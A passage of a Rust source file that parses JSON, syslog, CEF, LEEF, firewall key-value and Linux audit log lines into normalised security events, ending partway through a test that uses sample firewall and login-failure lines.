//! Turns raw lines into normalised events. The formats (JSON, syslog, CEF) are
//! code. Everything about a particular product lives in a YAML file, so a new
//! source needs no new code.
use crate::model::{Event, Finding, Level, Origin};
use anyhow::{bail, Context, Result};
use chrono::{Datelike, NaiveDateTime, TimeZone, Utc};
use regex::Regex;
use serde::Deserialize;
use serde_json::{Map, Value};
use std::collections::BTreeMap;
use std::path::Path;
use std::sync::OnceLock;

const MAX_LINE: usize = 256 * 1024;
const DAY_MS: i64 = 86_400_000;

/// Marks a stored line that came from an agent: OPEN host SEP path SEP offset SEP line.
const OPEN: char = '\u{1e}';
const SEP: char = '\u{1f}';

/// Adds where an agent read a line. `host` and `path` must be free of control characters.
pub fn wrap(host: &str, path: &str, utc_offset: i32, line: &str) -> String {
    format!("{OPEN}{host}{SEP}{path}{SEP}{utc_offset}{SEP}{line}")
}
/// For every other sender: a line that imitates the mark loses it.
pub fn plain(line: &str) -> &str {
    line.trim_start_matches(OPEN)
}
fn unwrap(line: &str) -> (Option<Origin>, &str) {
    let parts = || {
        let mut p = line.strip_prefix(OPEN)?.splitn(4, SEP);
        let o = Origin { host: p.next()?.into(), path: p.next()?.into(), utc_offset: p.next()?.parse().ok()? };
        Some((o, p.next()?))
    };
    parts().map_or((None, plain(line)), |(o, l)| (Some(o), l))
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
struct Def {
    id: String,
    #[serde(default)]
    #[allow(dead_code)]
    description: String,
    #[serde(default = "hundred")]
    order: i32,
    #[serde(rename = "match")]
    matcher: Match,
    #[serde(default)]
    class_uid: u32,
    #[serde(default)]
    logsource: LogSource,
    /// Set for products that watch other machines. The machine that sent the line
    /// is then not the machine the event is about.
    #[serde(default)]
    sensor: bool,
    /// Steps that pick a more exact log source from the value of one field.
    #[serde(default)]
    by: Vec<By>,
    /// Objects whose keys are copied to the top level, for wrapped formats. A path
    /// ending in ".*" does this for every object inside it.
    #[serde(default)]
    lift: Vec<String>,
    /// Field name -> other places it may be. Used when the field is missing or is
    /// an object, so rules can rely on one name.
    #[serde(default)]
    alias: BTreeMap<String, Vec<String>>,
    #[serde(default)]
    time: Vec<String>,
    /// Normalised name -> source fields, first non-empty wins.
    #[serde(default)]
    map: BTreeMap<String, Vec<String>>,
    #[serde(default)]
    extract: Vec<ExtractDef>,
    #[serde(default)]
    finding: Option<FindingDef>,
}
fn hundred() -> i32 {
    100
}
#[derive(Debug, Default, Deserialize)]
#[serde(default, deny_unknown_fields)]
struct Match {
    format: Option<String>,
    /// All of these must be present.
    exists: Vec<String>,
    /// At least one of these must be present.
    any: Vec<String>,
    equals: BTreeMap<String, Vec<String>>,
    /// Field -> regular expression it must match.
    pattern: BTreeMap<String, String>,
    /// Only lines that one of the patterns under `extract` fits, too.
    extract: bool,
    /// Only lines from one of these places. For events an agent makes itself, so
    /// that text in an ordinary log file cannot pose as one.
    origin: Vec<String>,
}
#[derive(Clone, Debug, Default, Deserialize)]
#[serde(default, deny_unknown_fields)]
struct LogSource {
    product: Option<String>,
    service: Option<String>,
    category: Option<String>,
}
#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
struct By {
    /// Only for events an earlier step gave this service.
    #[serde(default)]
    service: Option<String>,
    /// Only for events with all of these values.
    #[serde(default)]
    when: BTreeMap<String, String>,
    field: String,
    /// Value -> what it means. "*" stands for every other value.
    cases: BTreeMap<String, Case>,
}
#[derive(Debug, Default, Deserialize)]
#[serde(default, deny_unknown_fields)]
struct Case {
    class_uid: Option<u32>,
    product: Option<String>,
    service: Option<String>,
    category: Option<String>,
    set: BTreeMap<String, String>,
}
#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
struct ExtractDef {
    field: String,
    pattern: String,
    #[serde(default)]
    class_uid: Option<u32>,
    #[serde(default)]
    set: BTreeMap<String, String>,
}
#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
struct FindingDef {
    id: String,
    title: String,
    severity: String,
    #[serde(default)]
    levels: BTreeMap<String, String>,
}

struct Parser {
    def: Def,
    patterns: Vec<(String, Regex)>,
    /// In the order of the definition.
    extract: Vec<Regex>,
}

pub struct Parsers(Vec<Parser>);

const NAMES: &[&str] = &[
    "activity", "outcome", "host", "user", "src_ip", "dst_ip", "process", "cmdline", "domain", "hash", "message", "pid", "ppid",
];

/// Process numbers come as 4711, "4711" or, from Windows, "0x1267".
fn number(s: &str) -> Option<i64> {
    s.strip_prefix("0x").map_or_else(|| s.parse().ok(), |h| i64::from_str_radix(h, 16).ok()).filter(|n| (0..=u32::MAX as i64).contains(n))
}

fn assign(ev: &mut Event, name: &str, v: String) {
    let slot = match name {
        "activity" => &mut ev.activity,
        "outcome" => &mut ev.outcome,
        "host" => &mut ev.host,
        "user" => &mut ev.user,
        "src_ip" => &mut ev.src_ip,
        "dst_ip" => &mut ev.dst_ip,
        "process" => &mut ev.process,
        "cmdline" => &mut ev.cmdline,
        "domain" => &mut ev.domain,
        "hash" => &mut ev.hash,
        "message" => &mut ev.message,
        "pid" => return ev.pid = number(&v),
        "ppid" => return ev.ppid = number(&v),
        _ => return,
    };
    *slot = Some(v);
}

impl Parsers {
    pub fn load(dir: &Path) -> Result<Self> {
        let mut out = Vec::new();
        let mut paths: Vec<_> = std::fs::read_dir(dir)
            .with_context(|| format!("reading parsers from {}", dir.display()))?
            .filter_map(|e| e.ok().map(|e| e.path()))
            .filter(|p| p.extension().is_some_and(|x| x == "yml" || x == "yaml"))
            .collect();
        paths.sort();
        for p in paths {
            let text = std::fs::read_to_string(&p)?;
            out.push(Self::compile(&text).with_context(|| format!("in {}", p.display()))?);
        }
        out.sort_by_key(|p| p.def.order);
        Ok(Self(out))
    }

    fn compile(text: &str) -> Result<Parser> {
        let def: Def = yaml_serde::from_str(text)?;
        let sets = def.extract.iter().map(|e| &e.set).chain(def.by.iter().flat_map(|b| b.cases.values().map(|c| &c.set)));
        for name in def.map.keys().chain(sets.flat_map(|s| s.keys())) {
            if !NAMES.contains(&name.as_str()) {
                bail!("unknown normalised field '{name}'. Use one of: {}", NAMES.join(", "));
            }
        }
        let mut extract = Vec::new();
        for e in &def.extract {
            extract.push(Regex::new(&e.pattern)?);
        }
        let patterns = def.matcher.pattern.iter().map(|(f, p)| Ok((f.clone(), Regex::new(p)?))).collect::<Result<_>>()?;
        Ok(Parser { def, patterns, extract })
    }

    /// The normalised fields that some parser sets to a fixed value of its own.
    pub fn fixed(&self) -> Vec<&str> {
        let mut out: Vec<&str> = self
            .0
            .iter()
            .flat_map(|p| p.def.extract.iter().map(|e| &e.set).chain(p.def.by.iter().flat_map(|b| b.cases.values().map(|c| &c.set))))
            .flat_map(|s| s.keys().map(String::as_str))
            .collect();
        // "ip" searches both addresses.
        if out.iter().any(|n| n.ends_with("_ip")) {
            out.push("ip");
        }
        out.sort_unstable();
        out.dedup();
        out
    }

    pub fn len(&self) -> usize {
        self.0.len()
    }
    pub fn is_empty(&self) -> bool {
        self.0.is_empty()
    }

    /// Never fails: a line nobody recognises is still kept, as source "unparsed".
    pub fn parse(&self, tenant: &str, id: String, received: i64, line: &str) -> Event {
        let (origin, line) = unwrap(line);
        let line = clip(line.trim_start_matches('\u{feff}').trim_end_matches(['\r', '\n', '\0']), MAX_LINE);
        let (format, mut fields) = decode(line, received, origin.as_ref().map_or(0, |o| o.utc_offset));
        let mut ev = Event {
            id,
            tenant: tenant.into(),
            time: received,
            received,
            source: "unparsed".into(),
            raw: line.into(),
            ..Default::default()
        };
        let found = self.0.iter().find(|p| p.matches(format, &fields, origin.as_ref()));
        let mut times: Vec<String> = Vec::new();
        if let Some(p) = found {
            let d = &p.def;
            if !d.lift.is_empty() {
                // Rules write "New Value" as NewValue.
                let spaced: Vec<_> = fields.iter().filter(|(k, _)| k.contains(' ')).map(|(k, v)| (k.replace(' ', ""), v.clone())).collect();
                for (k, v) in spaced {
                    fields.entry(k).or_insert(v);
                }
            }
            for path in &d.lift {
                let (path, each) = path.strip_suffix(".*").map_or((path.as_str(), false), |p| (p, true));
                let Some(Value::Object(outer)) = get(&fields, path).cloned() else { continue };
                let groups = if each { outer.into_iter().filter_map(|(_, v)| v.as_object().cloned()).collect() } else { vec![outer] };
                for (k, v) in groups.into_iter().flatten() {
                    if k.contains(' ') {
                        fields.entry(k.replace(' ', "")).or_insert_with(|| v.clone());
                    }
                    fields.entry(k).or_insert(v);
                }
            }
            ev.source = d.id.clone();
            ev.class_uid = d.class_uid;
            ev.product = d.logsource.product.clone();
            ev.service = d.logsource.service.clone();
            ev.category = d.logsource.category.clone();
            // The first pattern that fits a field counts, for each field.
            let mut done: Vec<&str> = Vec::new();
            for (e, re) in d.extract.iter().zip(&p.extract) {
                if done.contains(&e.field.as_str()) {
                    continue;
                }
                let Some(text) = lines(&fields, &e.field) else { continue };
                let Some(caps) = re.captures(&text) else { continue };
                for name in re.capture_names().flatten() {
                    if let Some(m) = caps.name(name) {
                        fields.insert(name.into(), Value::String(m.as_str().into()));
                    }
                }
                for (k, v) in &e.set {
                    assign(&mut ev, k, v.clone());
                }
                ev.class_uid = e.class_uid.unwrap_or(ev.class_uid);
                done.push(&e.field);
            }
            for (name, places) in &d.alias {
                if fields.get(name).is_none_or(|v| v.is_object() || v.is_null()) {
                    if let Some(v) = places.iter().find_map(|p| get(&fields, p).filter(|v| !v.is_object()).cloned()) {
                        fields.insert(name.clone(), v);
                    }
                }
            }
            for (name, sources) in &d.map {
                if let Some(v) = sources.iter().find_map(|s| get_str(&fields, s).filter(|v| !v.is_empty() && v != "-")) {
                    assign(&mut ev, name, v);
                }
            }
            for by in &d.by {
                if by.service.is_some() && by.service != ev.service || by.when.iter().any(|(f, v)| get_str(&fields, f).as_deref() != Some(v)) {
                    continue;
                }
                if let Some(case) = get_str(&fields, &by.field).and_then(|v| by.cases.get(&v).or_else(|| by.cases.get("*"))) {
                    ev.class_uid = case.class_uid.unwrap_or(ev.class_uid);
                    ev.product = case.product.clone().or(ev.product.take());
                    ev.service = case.service.clone().or(ev.service.take());
                    ev.category = case.category.clone().or(ev.category.take());
                    for (k, v) in &case.set {
                        assign(&mut ev, k, v.clone());
                    }
                }
            }
            if let Some(f) = &d.finding {
                if let (Some(id), Some(title)) = (get_str(&fields, &f.id), get_str(&fields, &f.title)) {
                    let sev = get_str(&fields, &f.severity).unwrap_or_default();
                    // Some products say this about everything they see. "none" keeps that quiet.
                    let whole = sev.split_once('.').map_or("", |(n, _)| n);
                    let level = f.levels.get(&sev).or_else(|| f.levels.get(whole)).or_else(|| f.levels.get("*")).map_or(sev.as_str(), |l| l.as_str());
                    if level != "none" {
                        ev.finding = Some(Finding { id: format!("{}:{id}", d.id), title, level: Level::parse(level) });
                    }
                }
            }
            times.clone_from(&d.time);
        } else if format == "syslog" {
            ev.host = get_str(&fields, "host");
            ev.message = get_str(&fields, "message");
        }
        if let Some(o) = &origin {
            // Many machines call themselves localhost. The agent knows better.
            let vague = ev.host.as_deref().is_none_or(|h| matches!(h, "" | "-" | "localhost" | "localhost.localdomain"));
            if vague && !o.host.is_empty() && !found.is_some_and(|p| p.def.sensor) {
                ev.host = Some(o.host.clone());
            }
        }
        ev.origin = origin;
        // ::ffff:10.0.0.5 and 10.0.0.5 are the same machine.
        for ip in [&mut ev.src_ip, &mut ev.dst_ip] {
            if let Some(a) = ip.as_deref().and_then(|v| v.trim().parse::<std::net::IpAddr>().ok()) {
                *ip = Some(a.to_canonical().to_string());
            }
        }
        times.push("syslog_time".into());
        // A sender's clock can be wrong or forged. Accept up to a day ahead at
        // most, and otherwise trust our own clock.
        if let Some(t) = times.iter().find_map(|f| get(&fields, f).and_then(to_ms)) {
            if t > 0 && t <= received + DAY_MS {
                ev.time = t.min(received);
            }
        }
        ev.fields = fields;
        ev
    }
}

impl Parser {
    fn matches(&self, format: &str, fields: &Map<String, Value>, origin: Option<&Origin>) -> bool {
        let m = &self.def.matcher;
        m.format.as_deref().is_none_or(|f| f == format)
            && (m.origin.is_empty() || origin.is_some_and(|o| m.origin.contains(&o.path)))
            && m.exists.iter().all(|p| get(fields, p).is_some())
            && (m.any.is_empty() || m.any.iter().any(|p| get(fields, p).is_some()))
            && m.equals.iter().all(|(k, vs)| get_str(fields, k).is_some_and(|v| vs.contains(&v)))
            && self.patterns.iter().all(|(k, re)| get_str(fields, k).is_some_and(|v| re.is_match(&v)))
            && (!m.extract || self.def.extract.iter().zip(&self.extract).any(|(e, re)| lines(fields, &e.field).is_some_and(|v| re.is_match(&v))))
    }
}

pub fn clip(s: &str, max: usize) -> &str {
    if s.len() <= max {
        return s;
    }
    let mut end = max;
    while !s.is_char_boundary(end) {
        end -= 1;
    }
    &s[..end]
}

/// Exact key first, then a dotted path. A number in it is a place in a list.
pub fn get<'a>(m: &'a Map<String, Value>, path: &str) -> Option<&'a Value> {
    if let Some(v) = m.get(path) {
        return (!v.is_null()).then_some(v);
    }
    let (head, rest) = path.split_once('.')?;
    let (mut v, mut rest) = (m.get(head)?, rest);
    while let Value::Array(all) = v {
        let (n, more) = rest.split_once('.').unwrap_or((rest, ""));
        (v, rest) = (all.get(n.parse::<usize>().ok()?)?, more);
        if rest.is_empty() {
            return (!v.is_null()).then_some(v);
        }
    }
    get(v.as_object()?, rest)
}

pub fn get_str(m: &Map<String, Value>, path: &str) -> Option<String> {
    match get(m, path)? {
        Value::String(s) => Some(s.clone()),
        Value::Number(n) => Some(n.to_string()),
        Value::Bool(b) => Some(b.to_string()),
        _ => None,
    }
}

/// Like `get_str`, but a list of texts becomes one text with a line for each. Windows programs
/// may log values without names.
fn lines(m: &Map<String, Value>, path: &str) -> Option<String> {
    let v = get(m, path)?;
    match v.get("#text").unwrap_or(v) {
        Value::Array(all) => Some(all.iter().filter_map(Value::as_str).collect::<Vec<_>>().join("\n")),
        Value::String(s) => Some(s.clone()),
        _ => get_str(m, path),
    }
}

fn to_ms(v: &Value) -> Option<i64> {
    if let Some(n) = v.as_f64() {
        // Seconds, milliseconds, microseconds or nanoseconds, told apart by size.
        return Some(match n { n if n > 1e17 => (n / 1e6) as i64, n if n > 1e14 => (n / 1e3) as i64, n if n > 1e11 => n as i64, n => (n * 1000.0) as i64 });
    }
    let s = v.as_str()?.trim();
    // Java writes 10:00:00,123.
    let point = s.contains(',').then(|| s.replacen(',', ".", 1));
    let s = point.as_deref().unwrap_or(s);
    if let Ok(t) = chrono::DateTime::parse_from_rfc3339(s) {
        return Some(t.timestamp_millis());
    }
    for f in ["%Y-%m-%dT%H:%M:%S%.f%z", "%Y-%m-%d %H:%M:%S%.f%z", "%d/%b/%Y:%H:%M:%S %z"] {
        if let Ok(t) = chrono::DateTime::parse_from_str(s, f) {
            return Some(t.timestamp_millis());
        }
    }
    for f in ["%Y-%m-%d %H:%M:%S%.f", "%Y-%m-%dT%H:%M:%S%.f"] {
        if let Ok(t) = NaiveDateTime::parse_from_str(s, f) {
            return Some(t.and_utc().timestamp_millis());
        }
    }
    s.parse::<f64>().ok().and_then(|n| to_ms(&Value::from(n)))
}

/// Values in one line of JSON. Each takes far more memory than its text, and the number of
/// lines that are read at the same time is limited only by their text.
const MAX_VALUES: usize = 20_000;

fn object(t: &str) -> Option<Map<String, Value>> {
    if t.len() > MAX_VALUES && t.bytes().filter(|b| matches!(b, b',' | b'[' | b'{')).count() > MAX_VALUES {
        return None;
    }
    match serde_json::from_str(t) {
        Ok(Value::Object(m)) => Some(m),
        _ => None,
    }
}

fn decode(line: &str, now: i64, utc_offset: i32) -> (&'static str, Map<String, Value>) {
    let t = line.trim_start();
    if t.starts_with('{') {
        if let Some(m) = object(t) {
            return ("json", m);
        }
    }
    if let Some(m) = audit(t) {
        return ("audit", m);
    }
    let mut base = syslog(t, now, utc_offset);
    let message = base.as_ref().and_then(|m| get_str(m, "message")).unwrap_or_else(|| t.to_string());
    // Only where a message begins. Further on, it can be a name that somebody chose.
    static CEF: OnceLock<Regex> = OnceLock::new();
    let head = CEF.get_or_init(|| Regex::new(r"^(?:<\d{1,3}>)?(?:(?:[A-Z][a-z]{2} [ \d]\d (?:\d{4} )?\d\d:\d\d:\d\d|\d{4}-\d\d-\d\dT\S+) (?:\S+ )?)?(?P<kind>CEF|LEEF):").unwrap()).captures(t);
    let whole = head.and_then(|h| h.name("kind")).map_or(message.trim_start(), |k| &t[k.start()..]);
    if let Some((kind, m)) = cef(whole).map(|m| ("cef", m)).or_else(|| leef(whole).map(|m| ("leef", m))) {
        let mut all = base.take().unwrap_or_default();
        all.extend(m);
        return (kind, all);
    }
    if let Some(m) = base.as_ref().and_then(|_| audit(&message)) {
        let mut all = m;
        for (k, v) in base.take().unwrap_or_default() {
            all.entry(k).or_insert(v);
        }
        return ("audit", all);
    }
    if message.starts_with('{') {
        if let Some(inner) = object(&message) {
            // JSON inside syslog: keep the syslog host in case the JSON has none.
            let mut all = inner;
            for (k, v) in base.take().unwrap_or_default() {
                all.entry(k).or_insert(v);
            }
            return ("json", all);
        }
    }
    if base.is_none() {
        if let Some(m) = pairs(t) {
            return ("kv", m);
        }
    }
    match base {
        Some(m) => ("syslog", m),
        None => ("text", Map::from_iter([("message".to_string(), Value::String(t.into()))])),
    }
}

/// date=2026-12-24 devname="fw 1" action=deny, as many firewalls write.
fn pairs(line: &str) -> Option<Map<String, Value>> {
    static RE: OnceLock<(Regex, Regex)> = OnceLock::new();
    let (head, pair) = RE.get_or_init(|| {
        (
            Regex::new(r#"^(?:<\d{1,3}>)? *(?:\d )?(?:\w+: )?(?:(?:[A-Z][a-z]{2} [ \d]\d (?:\d{4} )?\d\d:\d\d:\d\d|\d{4}-\d\d-\d\dT\S+) (?:\S+ )?)?(?P<all>\w+=(?:"[^"]*"|\S*) +\w+=(?:"[^"]*"|\S*) +\w+=.*)$"#).unwrap(),
            Regex::new(r#"(?:^|\s)([\w.-]+)=("(?:[^"\\]|\\.)*"|\S*)"#).unwrap(),
        )
    });
    let all = head.captures(line)?.name("all")?.as_str();
    let mut m = Map::new();
    for c in pair.captures_iter(all).take(MAX_VALUES) {
        let v = c[2].strip_prefix('"').map_or_else(|| c[2].to_string(), |q| q.trim_end_matches('"').replace("\\\"", "\""));
        // The first one counts, because what an attacker can choose, such as an address of a page, comes later.
        m.entry(c[1].to_string()).or_insert(Value::String(v));
    }
    Some(m)
}

/// Clouds pack many events into one object, such as {"Records": [...]}. The events in it.
pub fn unfold(line: &str) -> Option<Vec<String>> {
    #[derive(Deserialize)]
    struct Pack<'a> {
        #[serde(borrow, alias = "Records", alias = "value")]
        records: Vec<&'a serde_json::value::RawValue>,
    }
    let t = line.trim_start();
    let rest = t.strip_prefix('{')?.trim_start();
    if !["\"Records\"", "\"records\""].iter().any(|k| rest.starts_with(k)) {
        return None;
    }
    let p: Pack = serde_json::from_str(t).ok()?;
    Some(p.records.into_iter().map(|r| r.get().to_string()).filter(|r| r.starts_with('{')).collect())
}

fn syslog(line: &str, now: i64, utc_offset: i32) -> Option<Map<String, Value>> {
    static RE: OnceLock<(Regex, Regex)> = OnceLock::new();
    let (r5424, r3164) = RE.get_or_init(|| {
        (
            Regex::new(r"^<(?P<pri>\d{1,3})>1 (?P<ts>\S+) (?P<host>\S+) (?P<app>\S+) (?P<pid>\S+) (?P<kind>\S+) (?:-|(?P<data>(?:\[(?:[^\]\\]|\\.)*\])+)) ?(?P<msg>(?s:.*))$").unwrap(),
            Regex::new(r"^(?:<(?P<pri>\d{1,3})>)?(?P<ts>[A-Z][a-z]{2} [ \d]\d \d\d:\d\d:\d\d|\d{4}-\d\d-\d\dT\S+|\d{4}-\d\d-\d\d \d\d:\d\d:\d\d\.\d+[+-]\d{4} ) ?(?P<host>\S+) (?P<app>[^\s\[:]+)(?:\[(?P<pid>\d+)\])?: ?(?P<msg>(?s:.*))$").unwrap(),
        )
    });
    let c = r5424.captures(line).or_else(|| r3164.captures(line))?;
    let mut m = Map::new();
    let mut put = |k: &str, v: String| {
        m.insert(k.into(), Value::String(v));
    };
    put("host", c["host"].into());
    put("app", c["app"].into());
    put("message", c["msg"].into());
    if let Some(p) = c.name("pid") {
        put("pid", p.as_str().into());
    }
    // Some firewalls put all they have to say in the block for data and leave the text empty.
    if let Some(d) = c.name("data").filter(|d| !d.as_str().starts_with("[timeQuality ")) {
        static PAIR: OnceLock<Regex> = OnceLock::new();
        let pair = PAIR.get_or_init(|| Regex::new(r#"([A-Za-z_][A-Za-z0-9_.@-]*)[=:]"((?:[^"\\]|\\.)*)""#).unwrap());
        for p in pair.captures_iter(d.as_str()).take(MAX_VALUES) {
            m.entry(p[1].to_string()).or_insert_with(|| Value::String(p[2].replace("\\\"", "\"").replace("\\]", "]")));
        }
        m.entry("msgid").or_insert_with(|| c["kind"].into());
    }
    if let Some(ts) = syslog_time(&c["ts"], now, utc_offset) {
        m.insert("syslog_time".into(), ts.into());
    }
    if let Some(p) = c.name("pri").and_then(|p| p.as_str().parse::<u32>().ok()) {
        m.insert("facility".into(), (p / 8).into());
        m.insert("severity".into(), (p % 8).into());
    }
    Some(m)
}

/// Classic syslog has no year or zone. Use the zone the agent reported, else UTC,
/// and the most recent match.
fn syslog_time(s: &str, now: i64, utc_offset: i32) -> Option<i64> {
    if let Some(t) = to_ms(&Value::String(s.into())) {
        return Some(t);
    }
    let year = Utc.timestamp_millis_opt(now).single()?.year();
    let at = |y: i32| {
        NaiveDateTime::parse_from_str(&format!("{y} {s}"), "%Y %b %e %H:%M:%S").ok().map(|t| t.and_utc().timestamp_millis() - utc_offset as i64 * 1000)
    };
    at(year).filter(|t| *t <= now + DAY_MS).or_else(|| at(year - 1))
}

/// The time that a classic line gives, read as UTC, and the machine that it names. None when
/// the line says its zone, or has no time.
pub fn without_zone(line: &str, now: i64) -> Option<(i64, &str)> {
    let l = if line.starts_with('<') { line.split_once('>')?.1 } else { line };
    let at = l.get(..15).filter(|t| t.starts_with(|c: char| c.is_ascii_uppercase()))?;
    let host = l[15..].strip_prefix(' ')?.split([' ', ':']).next()?;
    Some((syslog_time(at, now, 0)?, host))
}

/// Records of the Linux audit system: type=EXECVE msg=audit(1700000000.123:456): a0="ls"
fn audit(line: &str) -> Option<Map<String, Value>> {
    let start = line.starts_with("type=") || line.starts_with("node=") || line.starts_with("audit: type=");
    if !start {
        return None;
    }
    static RE: OnceLock<(Regex, Regex)> = OnceLock::new();
    let (head, pair) = RE.get_or_init(|| {
        (
            Regex::new(r"^(?:audit: )?(?:node=(?P<node>\S+) )?type=(?P<type>\S+) (?:msg=)?audit\((?P<ts>\d+\.\d+):(?P<id>\d+)\): ?").unwrap(),
            Regex::new(r#"([A-Za-z_][\w\-\[\]]*)=("[^"]*"|'[^']*'|[^\s\x1d]*)"#).unwrap(),
        )
    });
    let h = head.captures(line)?;
    let mut m = Map::new();
    let kind = h["type"].to_string();
    fn pairs(text: &str, kind: &str, pair: &Regex, m: &mut Map<String, Value>) {
        for c in pair.captures_iter(text) {
            let (k, v) = (&c[1], &c[2]);
            if let Some(inner) = v.strip_prefix('\'') {
                pairs(inner.trim_end_matches('\''), kind, pair, m);
                continue;
            }
            // The kernel writes text it does not trust as hexadecimal, without quotes.
            let argument = kind == "EXECVE" && k.starts_with('a') && k[1..].starts_with(|c: char| c.is_ascii_digit());
            let named = argument || matches!(k, "proctitle" | "name" | "exe" | "comm" | "cwd" | "cmd" | "acct" | "path" | "data");
            let text = match v.strip_prefix('"') {
                Some(q) => q.trim_end_matches('"').to_string(),
                None if named && v.len() >= 2 && v.bytes().all(|b| b.is_ascii_digit() || (b'A'..=b'F').contains(&b)) => match hex::decode(v) {
                    Ok(b) => String::from_utf8_lossy(&b).trim_end_matches('\0').replace('\0', " "),
                    Err(_) => v.into(),
                },
                None => v.into(),
            };
            m.entry(k.to_string()).or_insert(Value::String(text));
        }
    }
    pairs(&line[h.get(0)?.end()..], &kind, pair, &mut m);
    if kind == "EXECVE" {
        let args: Vec<String> = (0..).map_while(|i| get_str(&m, &format!("a{i}"))).collect();
        m.insert("cmdline".into(), args.join(" ").into());
    }
    m.insert("type".into(), kind.into());
    m.insert("audit_id".into(), h["id"].into());
    m.insert("audit_time".into(), h["ts"].parse::<f64>().ok()?.into());
    if let Some(n) = h.name("node") {
        m.insert("host".into(), n.as_str().into());
    }
    Some(m)
}

/// The format of IBM QRadar, which many security products can send:
/// LEEF:2.0|Vendor|Product|Version|EventID|^|src=10.0.0.5^usrName=mia
fn leef(s: &str) -> Option<Map<String, Value>> {
    let mut parts = s.strip_prefix("LEEF:")?.splitn(6, '|');
    let mut m = Map::new();
    for k in ["leef_version", "vendor", "device_product", "device_version", "signature_id"] {
        m.insert(k.into(), parts.next()?.into());
    }
    let mut rest = parts.next()?;
    let mut by = "\t".to_string();
    // Only the second version may name a separator: a character, or its number as 0x5E or x5E.
    if m["leef_version"].as_str().is_some_and(|v| v.starts_with('2')) {
        if let Some((c, more)) = rest.split_once('|').filter(|(c, _)| c.len() <= 6 && !c.contains('=')) {
            let hex = c.strip_prefix("0x").or_else(|| c.strip_prefix('x')).and_then(|h| u32::from_str_radix(h, 16).ok()).and_then(char::from_u32);
            if let Some(c) = hex.or_else(|| c.chars().next()) {
                by = c.into();
            }
            rest = more;
        }
    }
    // Some syslog services write a tab as "#011".
    let rest = if by == "\t" && !rest.contains('\t') { rest.replace("#011", "\t") } else { rest.into() };
    for (k, v) in rest.split(by.as_str()).take(MAX_VALUES).filter_map(|p| p.split_once('=')) {
        m.entry(k.trim().to_string()).or_insert(v.trim().into());
    }
    Some(m)
}

fn cef(s: &str) -> Option<Map<String, Value>> {
    let mut parts = Vec::new();
    let (mut cur, mut esc) = (String::new(), false);
    let mut it = s.strip_prefix("CEF:")?.char_indices();
    let mut rest = "";
    for (i, ch) in it.by_ref() {
        if esc {
            cur.push(ch);
            esc = false;
        } else if ch == '\\' {
            esc = true;
        } else if ch == '|' {
            parts.push(std::mem::take(&mut cur));
            if parts.len() == 7 {
                rest = &s["CEF:".len() + i + 1..];
                break;
            }
        } else {
            cur.push(ch);
        }
    }
    if parts.len() != 7 {
        return None;
    }
    let mut m = Map::new();
    for (k, v) in ["cef_version", "vendor", "device_product", "device_version", "signature_id", "name", "cef_severity"]
        .iter()
        .zip(parts)
    {
        m.insert((*k).into(), Value::String(v));
    }
    static KEY: OnceLock<Regex> = OnceLock::new();
    let key = KEY.get_or_init(|| Regex::new(r"(?:^|\s)([A-Za-z0-9_.\[\]-]+)=").unwrap());
    let hits: Vec<_> = key.captures_iter(rest).map(|c| (c.get(0).unwrap().start(), c.get(0).unwrap().end(), c[1].to_string())).collect();
    for (i, (_, end, k)) in hits.iter().enumerate() {
        let stop = hits.get(i + 1).map_or(rest.len(), |n| n.0);
        let v = rest[*end..stop].trim().replace("\\=", "=").replace("\\n", "\n").replace("\\\\", "\\");
        m.insert(k.clone(), Value::String(v));
    }
    Some(m)
}

#[cfg(test)]
mod tests {
    use super::*;
    const NOW: i64 = 1_798_000_000_000;

    #[test]
    fn clouds_firewalls_and_services_are_understood() {
        let p = Parsers::load(&Path::new(env!("CARGO_MANIFEST_DIR")).join("../parsers")).unwrap();
        // source, activity, outcome, host, user, from, to
        let want = [
            ("<189>date=2026-12-24 time=10:00:00 devname=\"fw 1\" devid=\"FG\" eventtime=1797000000000000000 logid=\"0100032002\" type=\"event\" subtype=\"system\" level=\"alert\" logdesc=\"Admin login failed\" user=\"admin\" ui=\"https(203.0.113.9)\" action=\"login\" status=\"failed\" msg=\"Administrator \\\"x\\\" failed\"", "fortigate logon failure fw 1 admin 203.0.113.9 -"),
            ("Dec 24 10:00:00 fw1 date=2026-12-24 time=10:00:00 devname=fw1 logid=\"1\" type=\"traffic\" subtype=\"forward\" srcip=10.0.0.5 srcport=5 dstip=198.51.100.7 dstport=443 action=\"accept\"", "fortigate accept - fw1 - 10.0.0.5 198.51.100.7"),
            ("<30>device=\"SFW\" date=2026-12-24 time=10:00:00 timezone=\"CET\" device_name=\"XG\" log_id=1 log_type=\"Event\" log_component=\"SSL VPN Authentication\" log_subtype=\"Authentication\" status=\"Failed\" user_name=\"mia\" src_ip=203.0.113.9 message=\"wrong\"", "sophos-firewall logon failure XG mia 203.0.113.9 -"),
            ("<166>Dec 24 2026 10:00:00 fw1 : %ASA-6-113005: AAA user authentication Rejected : reason = AAA failure : server = 10.1.1.1 : user = mia : user IP = 203.0.113.9", "cisco logon failure - mia 203.0.113.9 -"),
            ("<166>Dec 24 2026 10:00:00: %ASA-6-113015: AAA user authentication Rejected : reason = Invalid password : local database : user = mia", "cisco logon failure - mia - -"),
            ("<164>%ASA-4-106023: Deny tcp src outside:203.0.113.9/4711 dst inside:10.0.0.5/22 by access-group \"x\" [0x0, 0x0]", "cisco deny - - - 203.0.113.9 10.0.0.5"),
            ("<166>%ASA-6-605005: Login permitted from 10.0.0.9/5 to inside:10.0.0.1/ssh for user \"mia\"", "cisco logon success - mia 10.0.0.9 -"),
            ("<189>45: *Dec 24 10:00:00.123: %SEC_LOGIN-4-LOGIN_FAILED: Login failed [user: mia] [Source: 203.0.113.9] [localport: 22] [Reason: Login Authentication Failed] at 10:00:00 UTC", "cisco logon failure - mia 203.0.113.9 -"),
            ("<14>Dec 24 10:00:00 pa 1,2026/12/24 10:00:00,0070,SYSTEM,auth,2561,2026/12/24 10:00:00,,auth-fail,,0,0,general,medium,\"failed authentication for user 'mia'. Reason: Invalid username/password. From: 203.0.113.9.\",1,0x0", "paloalto logon failure - mia 203.0.113.9 -"),
